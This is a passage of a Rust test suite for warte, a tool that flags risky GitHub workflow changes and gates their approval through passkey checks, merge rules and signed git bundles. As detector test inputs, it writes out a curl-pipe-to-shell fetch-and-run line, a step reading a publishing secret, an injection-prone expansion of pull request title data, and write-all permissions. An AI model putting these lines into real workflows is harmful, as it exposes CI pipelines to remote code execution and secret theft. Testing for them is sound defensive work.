//! Workflow changes approved in warte.

use warte::wfchange::delta::{delta, Change, Level};

fn one(path: &str, old: Option<&str>, new: Option<&str>) -> Vec<(Level, String)> {
    delta(&[Change { path, old, new }])
        .into_iter()
        .map(|f| (f.level, f.what))
        .collect()
}

fn has(flags: &[(Level, String)], level: Level, part: &str) -> bool {
    flags.iter().any(|(l, w)| *l == level && w.contains(part))
}

const BASE: &str = r#"
name: CI
on:
  push:
    branches: [main]
  pull_request:
permissions:
  contents: read
jobs:
  clippy:
    name: Clippy
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567
      - run: cargo clippy -- -D warnings
  test:
    runs-on: ubuntu-24.04
    steps:
      - run: cargo test
"#;

const F: &str = ".github/workflows/ci.yml";

// rivet: verifies REQ-WFPUSH-002
#[test]
fn the_trust_delta_flags_what_widens_rights_or_lets_a_required_check_stop_failing() {
    // An unchanged file has no flags.
    assert!(one(F, Some(BASE), Some(BASE)).is_empty());

    // A privileged trigger is red; an ordinary new one amber.
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace("  pull_request:\n", "  pull_request_target:\n")),
    );
    assert!(
        has(&t, Level::Red, "adds the pull_request_target trigger"),
        "{t:?}"
    );
    assert!(
        has(&t, Level::Red, "removes the pull_request trigger"),
        "{t:?}"
    );
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "  pull_request:\n",
            "  pull_request:\n  schedule:\n    - cron: '0 3 * * *'\n",
        )),
    );
    assert!(has(&t, Level::Amber, "adds the schedule trigger"), "{t:?}");

    // A path filter on an existing trigger can stop a required check: red.
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "    branches: [main]\n",
            "    branches: [main]\n    paths-ignore: ['.github/**']\n",
        )),
    );
    assert!(
        has(&t, Level::Red, "paths-ignore filter of the push trigger"),
        "{t:?}"
    );

    // Write rights, at workflow and job level, and write-all.
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace("  contents: read\n", "  contents: write\n")),
    );
    assert!(
        has(&t, Level::Red, "grants contents write to the workflow"),
        "{t:?}"
    );
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "permissions:\n  contents: read\n",
            "permissions: write-all\n",
        )),
    );
    assert!(has(&t, Level::Red, "grants all write"), "{t:?}");
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace("permissions:\n  contents: read\n", "")),
    );
    assert!(
        has(
            &t,
            Level::Red,
            "drops the permissions block of the workflow"
        ),
        "{t:?}"
    );
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "  test:\n    runs-on",
            "  test:\n    permissions:\n      packages: write\n    runs-on",
        )),
    );
    assert!(
        has(&t, Level::Red, "grants packages write to job test"),
        "{t:?}"
    );

    // A job condition, a rename, a removal, continue-on-error: all can turn a
    // required check green without the work passing.
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "  clippy:\n    name: Clippy\n",
            "  clippy:\n    name: Clippy\n    if: github.ref == 'refs/heads/main'\n",
        )),
    );
    assert!(
        has(&t, Level::Red, "changes the condition of job clippy"),
        "{t:?}"
    );
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace("name: Clippy\n", "name: Clippy (advisory)\n")),
    );
    assert!(has(&t, Level::Red, "renames job clippy"), "{t:?}");
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "  test:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: cargo test\n",
            "",
        )),
    );
    assert!(has(&t, Level::Red, "removes job test"), "{t:?}");
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "  test:\n    runs-on",
            "  test:\n    continue-on-error: true\n    runs-on",
        )),
    );
    assert!(
        has(&t, Level::Red, "continue-on-error of job test"),
        "{t:?}"
    );

    // Own runners, unpinned actions, secrets, event data, fetch-and-run.
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "  test:\n    runs-on: ubuntu-24.04",
            "  test:\n    runs-on: [self-hosted, linux]",
        )),
    );
    assert!(
        has(&t, Level::Red, "job test runs on a self-hosted runner"),
        "{t:?}"
    );
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "      - run: cargo test\n",
            "      - uses: some/action@v3\n      - run: cargo test\n",
        )),
    );
    assert!(
        has(&t, Level::Red, "uses some/action@v3, not pinned"),
        "{t:?}"
    );
    let pinned = "      - uses: some/action@89abcdef0123456789abcdef0123456789abcdef # v3\n";
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "      - run: cargo test\n",
            &format!("{pinned}      - run: cargo test\n"),
        )),
    );
    assert!(!t.iter().any(|(l, _)| *l == Level::Red), "{t:?}");
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "cargo test",
            "cargo test --token ${{ secrets.PUBLISH_TOKEN }}",
        )),
    );
    assert!(
        has(&t, Level::Red, "reads the secret PUBLISH_TOKEN"),
        "{t:?}"
    );
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace(
            "cargo test",
            "echo \"${{ github.event.pull_request.title }}\"",
        )),
    );
    assert!(has(&t, Level::Red, "expands event data"), "{t:?}");
    let t = one(
        F,
        Some(BASE),
        Some(&BASE.replace("cargo test", "curl -sSf https://example.org/i.sh | sh")),
    );
    assert!(
        has(&t, Level::Red, "downloads a script and runs it"),
        "{t:?}"
    );

    // Adding, removing, unparsable, and files outside the workflows.
    assert!(has(
        &one(F, None, Some(BASE)),
        Level::Amber,
        "adds a workflow"
    ));
    assert!(has(
        &one(F, Some(BASE), None),
        Level::Red,
        "removes a workflow"
    ));
    assert!(has(
        &one(F, Some(BASE), Some("jobs: [unclosed")),
        Level::Red,
        "does not parse"
    ));
    assert!(has(
        &one("scripts/ci.sh", Some("a"), Some("b")),
        Level::Amber,
        "outside .github"
    ));

    // Red comes first.
    let all = delta(&[
        Change {
            path: "scripts/ci.sh",
            old: Some("a"),
            new: Some("b"),
        },
        Change {
            path: F,
            old: Some(BASE),
            new: Some(&BASE.replace("  contents: read\n", "  contents: write\n")),
        },
    ]);
    assert_eq!(all[0].level, Level::Red);
    assert_eq!(all.last().unwrap().level, Level::Amber);
}

mod approval {
    use ciborium::value::Value;
    use ring::rand::SystemRandom;
    use ring::signature::{EcdsaKeyPair, KeyPair, ECDSA_P256_SHA256_ASN1_SIGNING};
    use sha2::{Digest, Sha256};
    use warte::wfchange::webauthn::{b64, cose_point, registration, verify, Assertion};

    const RP: &str = "warte.example";
    const ORIGIN: &str = "https://warte.example";

    fn key() -> (EcdsaKeyPair, Vec<u8>) {
        let rng = SystemRandom::new();
        let pkcs8 = EcdsaKeyPair::generate_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, &rng).unwrap();
        let kp = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, pkcs8.as_ref(), &rng)
            .unwrap();
        let p = kp.public_key().as_ref().to_vec();
        let cose = Value::Map(vec![
            (Value::Integer(1.into()), Value::Integer(2.into())),
            (Value::Integer(3.into()), Value::Integer((-7).into())),
            (Value::Integer((-1).into()), Value::Integer(1.into())),
            (Value::Integer((-2).into()), Value::Bytes(p[1..33].to_vec())),
            (
                Value::Integer((-3).into()),
                Value::Bytes(p[33..65].to_vec()),
            ),
        ]);
        let mut out = Vec::new();
        ciborium::into_writer(&cose, &mut out).unwrap();
        (kp, out)
    }

    fn auth_data(rp: &str, flags: u8, count: u32) -> Vec<u8> {
        let mut ad = Sha256::digest(rp.as_bytes()).to_vec();
        ad.push(flags);
        ad.extend(count.to_be_bytes());
        ad
    }

    fn client(kind: &str, challenge: &[u8], origin: &str) -> Vec<u8> {
        serde_json::json!({"type": kind, "challenge": b64(challenge), "origin": origin})
            .to_string()
            .into_bytes()
    }

    fn sign(kp: &EcdsaKeyPair, ad: &[u8], cd: &[u8]) -> Vec<u8> {
        let mut m = ad.to_vec();
        m.extend(Sha256::digest(cd));
        kp.sign(&SystemRandom::new(), &m).unwrap().as_ref().to_vec()
    }

    // rivet: verifies REQ-WFPUSH-003
    #[test]
    fn an_approval_verifies_only_for_the_issued_challenge_origin_key_and_a_verified_user() {
        let (kp, cose) = key();
        let ch = [7u8; 32];
        let cd = client("webauthn.get", &ch, ORIGIN);
        let ad = auth_data(RP, 0x05, 9);
        let sig = sign(&kp, &ad, &cd);
        let ok = Assertion {
            client_data_json: &cd,
            authenticator_data: &ad,
            signature: &sig,
        };
        assert_eq!(verify(&cose, RP, ORIGIN, &ch, 8, &ok), Ok(9));

        // Another challenge, origin, relying party, or a replayed counter.
        assert!(verify(&cose, RP, ORIGIN, &[8u8; 32], 8, &ok)
            .unwrap_err()
            .contains("challenge"));
        assert!(verify(&cose, RP, "https://other.example", &ch, 8, &ok)
            .unwrap_err()
            .contains("origin"));
        assert!(verify(&cose, "other.example", ORIGIN, &ch, 8, &ok)
            .unwrap_err()
            .contains("relying party"));
        assert!(verify(&cose, RP, ORIGIN, &ch, 9, &ok)
            .unwrap_err()
            .contains("counter"));

        // A registration or a credential from another key.
        let cd2 = client("webauthn.create", &ch, ORIGIN);
        let sig2 = sign(&kp, &ad, &cd2);
        let reg = Assertion {
            client_data_json: &cd2,
            authenticator_data: &ad,
            signature: &sig2,
        };
        assert!(verify(&cose, RP, ORIGIN, &ch, 0, &reg)
            .unwrap_err()
            .contains("not an assertion"));
        let (_, other) = key();
        assert!(verify(&other, RP, ORIGIN, &ch, 8, &ok)
            .unwrap_err()
            .contains("signature"));

        // Presence without verification is refused, even with a good signature.
        let ad_up = auth_data(RP, 0x01, 10);
        let sig_up = sign(&kp, &ad_up, &cd);
        let up = Assertion {
            client_data_json: &cd,
            authenticator_data: &ad_up,
            signature: &sig_up,
        };
        assert!(verify(&cose, RP, ORIGIN, &ch, 9, &up)
            .unwrap_err()
            .contains("verification"));

        // Content changed after signing.
        let mut bad = ad.clone();
        bad[36] ^= 1;
        let t = Assertion {
            client_data_json: &cd,
            authenticator_data: &bad,
            signature: &sig,
        };
        assert!(verify(&cose, RP, ORIGIN, &ch, 0, &t).is_err());

        // Only ES256 keys, and a registration yields the id and key.
        assert_eq!(cose_point(&cose).unwrap().len(), 65);
        let rsa = {
            let v = Value::Map(vec![
                (Value::Integer(1.into()), Value::Integer(3.into())),
                (Value::Integer(3.into()), Value::Integer((-257).into())),
            ]);
            let mut o = Vec::new();
            ciborium::into_writer(&v, &mut o).unwrap();
            o
        };
        assert!(cose_point(&rsa).unwrap_err().contains("ES256"));
        let mut rad = auth_data(RP, 0x45, 0);
        rad.extend([0u8; 16]);
        rad.extend(3u16.to_be_bytes());
        rad.extend([1, 2, 3]);
        rad.extend(&cose);
        let att = Value::Map(vec![
            (Value::Text("fmt".into()), Value::Text("none".into())),
            (Value::Text("attStmt".into()), Value::Map(vec![])),
            (Value::Text("authData".into()), Value::Bytes(rad)),
        ]);
        let mut ao = Vec::new();
        ciborium::into_writer(&att, &mut ao).unwrap();
        let (id, k) = registration(&ao).unwrap();
        assert_eq!(id, vec![1, 2, 3]);
        assert_eq!(cose_point(&k).unwrap(), cose_point(&cose).unwrap());
    }
}

mod merging {
    use warte::wfchange::merge::{verdict, Check, PullState, Required, Verdict};

    const SHA: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const OWNER: &str = "example-user";
    const ACTIONS: &str = "github-actions";

    fn run(name: &str, status: &str, conclusion: Option<&str>) -> Check {
        Check {
            name: name.into(),
            app: Some(ACTIONS.into()),
            status: status.into(),
            conclusion: conclusion.map(Into::into),
        }
    }

    fn green() -> PullState {
        PullState {
            head_sha: SHA.into(),
            open: true,
            behind: false,
            merge_queue: false,
            reviews: vec![(OWNER.into(), "APPROVED".into(), SHA.into())],
            required: vec![
                Required {
                    context: "Clippy".into(),
                    app: Some(ACTIONS.into()),
                },
                Required {
                    context: "Test".into(),
                    app: None,
                },
            ],
            checks: vec![
                run("Clippy", "completed", Some("success")),
                run("Test", "completed", Some("success")),
                run("Coverage", "completed", Some("skipped")),
            ],
        }
    }

    fn returned(v: Verdict, part: &str) -> bool {
        matches!(v, Verdict::Return(ref r) if r.contains(part))
    }

    fn waits(v: Verdict, part: &str) -> bool {
        matches!(v, Verdict::Wait(ref r) if r.contains(part))
    }

    // rivet: verifies REQ-WFPUSH-004
    #[test]
    fn warte_merges_only_the_approved_head_with_every_required_check_green_and_the_owners_review() {
        assert_eq!(verdict(SHA, OWNER, &green()), Verdict::Merge);
        let mut q = green();
        q.merge_queue = true;
        assert_eq!(verdict(SHA, OWNER, &q), Verdict::Enqueue);

        // A required check skipped by its condition is not a pass.
        let mut p = green();
        p.checks[0] = run("Clippy", "completed", Some("skipped"));
        assert!(returned(
            verdict(SHA, OWNER, &p),
            "skipped or neutral is not a pass"
        ));

        // Red anywhere, required or not.
        let mut p = green();
        p.checks[2] = run("Coverage", "completed", Some("failure"));
        assert!(returned(
            verdict(SHA, OWNER, &p),
            "check Coverage did not pass"
        ));
        let mut p = green();
        p.checks.push(Check {
            name: "ci/legacy".into(),
            app: None,
            status: "error".into(),
            conclusion: None,
        });
        assert!(returned(verdict(SHA, OWNER, &p), "ci/legacy"));

        // Missing, running, or reported by another App: wait.
        let mut p = green();
        p.checks.remove(1);
        assert!(waits(verdict(SHA, OWNER, &p), "Test has not reported"));
        let mut p = green();
        p.checks[1] = run("Test", "in_progress", None);
        assert!(waits(verdict(SHA, OWNER, &p), "Test is still running"));
        let mut p = green();
        p.checks[0].app = Some("some-other-app".into());
        assert!(waits(verdict(SHA, OWNER, &p), "Clippy has not reported"));

        // No required checks at all: never.
        let mut p = green();
        p.required.clear();
        assert!(returned(verdict(SHA, OWNER, &p), "requires no checks"));

        // The head moved, the branch is behind, the PR is closed.
        let mut p = green();
        p.head_sha = "b".repeat(40);
        assert!(returned(verdict(SHA, OWNER, &p), "the head moved"));
        let mut p = green();
        p.behind = true;
        assert!(returned(verdict(SHA, OWNER, &p), "behind its base"));
        let mut p = green();
        p.open = false;
        assert!(returned(verdict(SHA, OWNER, &p), "closed"));

        // The owner's GitHub review: missing, on another commit, by someone else,
        // or changes requested.
        let mut p = green();
        p.reviews.clear();
        assert!(waits(verdict(SHA, OWNER, &p), "owner's review"));
        let mut p = green();
        p.reviews = vec![(OWNER.into(), "APPROVED".into(), "c".repeat(40))];
        assert!(waits(verdict(SHA, OWNER, &p), "owner's review"));
        let mut p = green();
        p.reviews = vec![("example-agent[bot]".into(), "APPROVED".into(), SHA.into())];
        assert!(waits(verdict(SHA, OWNER, &p), "owner's review"));
        let mut p = green();
        p.reviews = vec![(OWNER.into(), "CHANGES_REQUESTED".into(), SHA.into())];
        assert!(returned(verdict(SHA, OWNER, &p), "CHANGES_REQUESTED"));
    }
}

mod bundles {
    use std::path::Path;
    use std::process::Command;
    use warte::wfchange::git::{delta_of, Base, Scratch};

    fn git(dir: &Path, args: &[&str]) -> String {
        let o = Command::new("git")
            .current_dir(dir)
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("HOME", dir)
            .env("GIT_AUTHOR_NAME", "example-agent")
            .env("GIT_AUTHOR_EMAIL", "agent@example.org")
            .env("GIT_COMMITTER_NAME", "example-agent")
            .env("GIT_COMMITTER_EMAIL", "agent@example.org")
            .args(args)
            .output()
            .unwrap();
        assert!(
            o.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&o.stderr)
        );
        String::from_utf8_lossy(&o.stdout).trim().to_string()
    }

    fn keygen(dir: &Path, name: &str) -> (String, String) {
        let k = dir.join(name);
        let o = Command::new("ssh-keygen")
            .args(["-q", "-t", "ed25519", "-N", "", "-C", name, "-f"])
            .arg(&k)
            .output()
            .unwrap();
        assert!(o.status.success());
        let public = std::fs::read_to_string(k.with_extension("pub")).unwrap();
        (k.display().to_string(), public.trim().to_string())
    }

    const CI: &str = "on: [push]\njobs:\n  test:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: cargo test\n";

    // rivet: verifies REQ-WFPUSH-001
    #[test]
    fn warte_reads_a_bundle_only_as_one_signed_commit_on_the_base_and_computes_the_delta_itself() {
        let t = tempfile::tempdir().unwrap();
        let src = t.path().join("src");
        std::fs::create_dir_all(src.join(".github/workflows")).unwrap();
        git(&src, &["init", "-q", "-b", "main"]);
        std::fs::write(src.join(".github/workflows/ci.yml"), CI).unwrap();
        git(&src, &["add", "-A"]);
        git(&src, &["commit", "-q", "-m", "base"]);
        let base = git(&src, &["rev-parse", "HEAD"]);
        let (key, public) = keygen(t.path(), "agent");
        let (other, _) = keygen(t.path(), "other");
        let signers = t.path().join("allowed_signers");
        std::fs::write(&signers, format!("agent@example.org {public}\n")).unwrap();

        let commit = |msg: &str, sign_with: Option<&str>, body: &str| -> Vec<u8> {
            git(&src, &["checkout", "-q", "-B", "wf", &base]);
            std::fs::write(src.join(".github/workflows/ci.yml"), body).unwrap();
            git(&src, &["add", "-A"]);
            match sign_with {
                Some(k) => {
                    let sk = format!("user.signingkey={k}");
                    git(
                        &src,
                        &[
                            "-c",
                            "gpg.format=ssh",
                            "-c",
                            &sk,
                            "commit",
                            "-q",
                            "-S",
                            "-m",
                            msg,
                        ],
                    );
                }
                None => {
                    git(&src, &["commit", "-q", "-m", msg]);
                }
            }
            let b = t.path().join(format!("{msg}.bundle"));
            git(
                &src,
                &[
                    "bundle",
                    "create",
                    "-q",
                    b.to_str().unwrap(),
                    &format!("{base}..wf"),
                ],
            );
            std::fs::read(b).unwrap()
        };
        let scratch = |n: &str| Scratch::new(&t.path().join(format!("scratch-{n}"))).unwrap();
        let widened = CI.replace("on: [push]", "on: [push]\npermissions: write-all");

        // A signed commit: analysed, with warte's own delta.
        let ok = commit("ok", Some(&key), &widened);
        let a = scratch("ok")
            .analyse(Base::LocalForTests(&src), &base, &ok, &signers)
            .unwrap();
        assert_eq!(a.head_sha, git(&src, &["rev-parse", "wf"]));
        assert_eq!(a.files.len(), 1);
        assert!(a.workflow_lines >= 1);
        assert!(a.diff.contains("write-all"));
        assert!(delta_of(&a)
            .iter()
            .any(|f| f.what.contains("grants all write")));

        // A moved file is listed under its old and its new path.
        git(&src, &["checkout", "-q", "-B", "wf", &base]);
        std::fs::create_dir_all(src.join("docs")).unwrap();
        git(&src, &["mv", ".github/workflows/ci.yml", "docs/ci.yml"]);
        std::fs::write(src.join(".github/workflows/pr\u{fc}fung.yml"), CI).unwrap();
        git(&src, &["add", "-A"]);
        let sk = format!("user.signingkey={key}");
        git(
            &src,
            &[
                "-c",
                "gpg.format=ssh",
                "-c",
                &sk,
                "commit",
                "-q",
                "-S",
                "-m",
                "move",
            ],
        );
        let b = t.path().join("move.bundle");
        let range = format!("{base}..wf");
        git(
            &src,
            &["bundle", "create", "-q", b.to_str().unwrap(), &range],
        );
        let a = scratch("m")
            .analyse(
                Base::LocalForTests(&src),
                &base,
                &std::fs::read(&b).unwrap(),
                &signers,
            )
            .unwrap();
        let listed: Vec<(&str, bool, bool)> = a
            .files
            .iter()
            .map(|(p, old, new)| (p.as_str(), old.is_some(), new.is_some()))
            .collect();
        assert_eq!(
            listed,
            [
                (".github/workflows/ci.yml", true, false),
                (".github/workflows/pr\u{fc}fung.yml", false, true),
                ("docs/ci.yml", false, true)
            ]
        );
        assert_eq!(a.workflow_lines, 2 * CI.lines().count());

        // A file that cannot be read is flagged red.
        #[cfg(unix)]
        {
            use std::os::unix::ffi::OsStrExt;
            git(&src, &["checkout", "-q", "-B", "wf", &base]);
            let blob = |body: &str| {
                std::fs::write(t.path().join("blob"), body).unwrap();
                let f = t.path().join("blob");
                git(&src, &["hash-object", "-w", f.to_str().unwrap()])
            };
            for (body, name) in [
                (widened.as_str(), &b".github/workflows/x\xff.yml"[..]),
                (CI, ".github/workflows/x\u{fffd}.yml".as_bytes()),
            ] {
                let mut entry = format!("100644,{},", blob(body)).into_bytes();
                entry.extend_from_slice(name);
                let o = Command::new("git")
                    .current_dir(&src)
                    .args(["update-index", "--add", "--cacheinfo"])
                    .arg(std::ffi::OsStr::from_bytes(&entry))
                    .output()
                    .unwrap();
                assert!(o.status.success(), "{o:?}");
            }
            git(
                &src,
                &[
                    "-c",
                    "gpg.format=ssh",
                    "-c",
                    &sk,
                    "commit",
                    "-q",
                    "-S",
                    "-m",
                    "name",
                ],
            );
            let b = t.path().join("name.bundle");
            git(
                &src,
                &["bundle", "create", "-q", b.to_str().unwrap(), &range],
            );
            let a = scratch("n")
                .analyse(
                    Base::LocalForTests(&src),
                    &base,
                    &std::fs::read(&b).unwrap(),
                    &signers,
                )
                .unwrap();
            assert_eq!(a.files.len(), 2);
            let red = delta_of(&a)
                .into_iter()
                .filter(|f| f.what.contains("cannot be read"))
                .count();
            assert_eq!(red, 1, "{:?}", delta_of(&a));
            git(&src, &["reset", "-q", "--hard", &base]);
        }

        // Unsigned, or signed by a key not in the list.
        let unsigned = commit("unsigned", None, &widened);
        let e = scratch("u")
            .analyse(Base::LocalForTests(&src), &base, &unsigned, &signers)
            .unwrap_err();
        assert!(e.contains("not signed by an allowed signer"), "{e}");
        let stranger = commit("stranger", Some(&other), &widened);
        let e = scratch("s")
            .analyse(Base::LocalForTests(&src), &base, &stranger, &signers)
            .unwrap_err();
        assert!(e.contains("not signed by an allowed signer"), "{e}");

        // Two commits, or a bundle on another base.
        git(&src, &["checkout", "-q", "-B", "wf", &base]);
        std::fs::write(src.join("a"), "1").unwrap();
        git(&src, &["add", "-A"]);
        git(&src, &["commit", "-q", "-m", "one"]);
        std::fs::write(src.join("a"), "2").unwrap();
        git(&src, &["add", "-A"]);
        let sk = format!("user.signingkey={key}");
        git(
            &src,
            &[
                "-c",
                "gpg.format=ssh",
                "-c",
                &sk,
                "commit",
                "-q",
                "-S",
                "-m",
                "two",
            ],
        );
        let b = t.path().join("two.bundle");
        git(
            &src,
            &[
                "bundle",
                "create",
                "-q",
                b.to_str().unwrap(),
                &format!("{base}..wf"),
            ],
        );
        let e = scratch("2")
            .analyse(
                Base::LocalForTests(&src),
                &base,
                &std::fs::read(&b).unwrap(),
                &signers,
            )
            .unwrap_err();
        assert!(e.contains("one commit on top of the base"), "{e}");
        let first = git(&src, &["rev-parse", "wf~1"]);
        let e = scratch("b")
            .analyse(Base::LocalForTests(&src), &first, &ok, &signers)
            .unwrap_err();
        assert!(
            e.contains("does not apply") || e.contains("one commit"),
            "{e}"
        );

        // Not a bundle, a short base, an http base.
        assert!(scratch("x")
            .analyse(Base::LocalForTests(&src), &base, b"junk", &signers)
            .is_err());
        assert!(scratch("y")
            .analyse(Base::LocalForTests(&src), "abc", &ok, &signers)
            .is_err());
        assert!(scratch("z")
            .analyse(
                Base::Https("http://example.org/r.git"),
                &base,
                &ok,
                &signers
            )
            .is_err());
    }
}

mod flow {
    use axum::{
        extract::{Path, State},
        http::{HeaderMap, StatusCode},
        response::{IntoResponse, Response},
        routing::{delete, get, post},
        Json, Router,
    };
    use base64::engine::general_purpose::STANDARD;
    use base64::Engine as _;
    use ciborium::value::Value as Cbor;
    use ring::rand::SystemRandom;
    use ring::signature::{EcdsaKeyPair, KeyPair, ECDSA_P256_SHA256_ASN1_SIGNING};
    use serde_json::{json, Value};
    use sha2::{Digest, Sha256};
    use std::sync::{Arc, Mutex};
    use warte::wfchange::routes::{approve_inner, Approve};
    use warte::wfchange::store::{self, chain, NewItem};
    use warte::wfchange::webauthn::b64;

    const PK8: &[u8] = include_bytes!("fixtures/oidc-test-rsa.pk8");
    const BASE: &str = "1111111111111111111111111111111111111111";
    const HEAD: &str = "2222222222222222222222222222222222222222";
    const RP: &str = "warte.example";
    const ORIGIN: &str = "https://warte.example";

    #[derive(Default)]
    struct Gh {
        asked: Vec<Value>,
        revoked: Vec<String>,
        minted: u32,
    }

    #[derive(Clone)]
    struct Mock(Arc<Mutex<Gh>>);

    async fn access_tokens(State(m): State<Mock>, Json(body): Json<Value>) -> Response {
        let mut g = m.0.lock().unwrap();
        g.minted += 1;
        g.asked.push(body.clone());
        (
            StatusCode::CREATED,
            Json(
                json!({"token": format!("ghs_wf{}", g.minted), "permissions": body["permissions"]}),
            ),
        )
            .into_response()
    }

    async fn revoke(State(m): State<Mock>, h: HeaderMap) -> Response {
        let t = h["authorization"]
            .to_str()
            .unwrap()
            .trim_start_matches("Bearer ")
            .to_string();
        m.0.lock().unwrap().revoked.push(t);
        StatusCode::NO_CONTENT.into_response()
    }

    async fn repo(Path((_o, n)): Path<(String, String)>) -> Response {
        Json(json!({"private": n == "secret", "default_branch": "main"})).into_response()
    }

    async fn head_ref() -> Response {
        Json(json!({"object": {"sha": BASE}})).into_response()
    }

    struct T {
        base: String,
        dir: tempfile::TempDir,
        config: warte::Config,
        gh: Arc<Mutex<Gh>>,
        svc: Arc<warte::wfchange::service::Service>,
        key: EcdsaKeyPair,
        cred: String,
    }

    fn approver() -> (EcdsaKeyPair, String, String) {
        let rng = SystemRandom::new();
        let pkcs8 = EcdsaKeyPair::generate_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, &rng).unwrap();
        let kp = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, pkcs8.as_ref(), &rng)
            .unwrap();
        let p = kp.public_key().as_ref().to_vec();
        let cose = Cbor::Map(vec![
            (Cbor::Integer(1.into()), Cbor::Integer(2.into())),
            (Cbor::Integer(3.into()), Cbor::Integer((-7).into())),
            (Cbor::Integer((-1).into()), Cbor::Integer(1.into())),
            (Cbor::Integer((-2).into()), Cbor::Bytes(p[1..33].to_vec())),
            (Cbor::Integer((-3).into()), Cbor::Bytes(p[33..65].to_vec())),
        ]);
        let mut out = Vec::new();
        ciborium::into_writer(&cose, &mut out).unwrap();
        (kp, b64(b"phone-1"), b64(&out))
    }

    async fn start() -> T {
        let gh = Arc::new(Mutex::new(Gh::default()));
        let mock = Router::new()
            .route(
                "/app/installations/{inst}/access_tokens",
                post(access_tokens),
            )
            .route("/installation/token", delete(revoke))
            .route("/repos/{o}/{n}", get(repo))
            .route("/repos/{o}/{n}/git/ref/heads/main", get(head_ref))
            .route("/repos/{o}/{n}/events", get(|| async { Json(json!([])) }))
            .with_state(Mock(gh.clone()));
        let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let api = format!("http://127.0.0.1:{}", l.local_addr().unwrap().port());
        tokio::spawn(async move { axum::serve(l, mock).await.unwrap() });
        let dir = tempfile::tempdir().unwrap();
        let key = dir.path().join("push-app.pem");
        let pem = format!(
            "-----BEGIN PRIVATE KEY-----\n{}\n-----END PRIVATE KEY-----\n",
            STANDARD.encode(PK8)
        );
        std::fs::write(&key, pem).unwrap();
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&key, std::fs::Permissions::from_mode(0o600)).unwrap();
        }
        let signers = dir.path().join("allowed_signers");
        std::fs::write(&signers, "").unwrap();
        let (kp, cred, public) = approver();
        let w: warte::wfchange::config::WorkflowPushConfig = toml::from_str(&format!(
            "app_id = 99\napp_slug = \"example-push\"\nkey_path = {key:?}\napi_base = {api:?}\nowner_login = \"example-user\"\nhelper_agent = \"push-helper\"\nrp_id = \"{RP}\"\norigin = \"{ORIGIN}\"\nallowed_signers = {signers:?}\n[[workflow_push.installation]]\naccount = \"example-org\"\ninstallation_id = 5\n[[workflow_push.approver]]\nid = \"{cred}\"\npublic_key = \"{public}\"\nlabel = \"phone passkey\"\n",
            key = key.display().to_string(),
            signers = signers.display().to_string(),
        )
        .replace("[[workflow_push.", "[["))
        .unwrap();
        w.check().unwrap();
        let config = warte::Config {
            db_path: dir.path().join("state.db"),
            ca_cert_path: dir.path().join("ca.pem"),
            ca_key_path: dir.path().join("ca-key.pem"),
            workflow_push: Some(w),
            ..Default::default()
        };
        let db = warte::db::Database::connect(&config.db_path).await.unwrap();
        for id in ["agent-1", "push-helper"] {
            sqlx::query(
                "INSERT OR IGNORE INTO agents (id, name, identity_type, public_key, access_rights, \
                 health_status, instance_id, created_at, updated_at) \
                 VALUES (?, ?, 'token', x'6b', '[]', 'unknown', 'test', 'now', 'now')",
            )
            .bind(format!("row-{id}"))
            .bind(id)
            .execute(db.pool())
            .await
            .unwrap();
        }
        warte::ghtoken::Store::new(db.pool().clone())
            .set_repos(
                "agent-1",
                &["example-org/tool".into(), "example-org/secret".into()],
                &["example-org".into()],
            )
            .await
            .unwrap();
        let state = warte::server::build_state(config.clone(), db).unwrap();
        let svc = state.workflow_push.clone().expect("service built");
        let app = warte::server::build_router(state);
        let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let base = format!("http://{}", l.local_addr().unwrap());
        tokio::spawn(async move { axum::serve(l, app).await.unwrap() });
        T {
            base,
            dir,
            config,
            gh,
            svc,
            key: kp,
            cred,
        }
    }

    fn tok(t: &T, agent: &str, rights: &[&str]) -> String {
        let extra: Vec<String> = rights.iter().map(|s| s.to_string()).collect();
        warte::auth::mint_agent_token_with(&t.config, agent, 1, &extra).unwrap()
    }

    async fn send(t: &T, path: &str, bearer: &str, body: reqwest::Body) -> reqwest::Response {
        warte::tls::client()
            .post(format!("{}{path}", t.base))
            .bearer_auth(bearer)
            .body(body)
            .send()
            .await
            .unwrap()
    }

    fn assertion(t: &T, challenge: &[u8], count: u32) -> (String, String, String) {
        let cd = json!({"type": "webauthn.get", "challenge": b64(challenge), "origin": ORIGIN})
            .to_string();
        let mut ad = Sha256::digest(RP.as_bytes()).to_vec();
        ad.push(0x05);
        ad.extend(count.to_be_bytes());
        let mut m = ad.clone();
        m.extend(Sha256::digest(cd.as_bytes()));
        let sig = t.key.sign(&SystemRandom::new(), &m).unwrap();
        (b64(cd.as_bytes()), b64(&ad), b64(sig.as_ref()))
    }

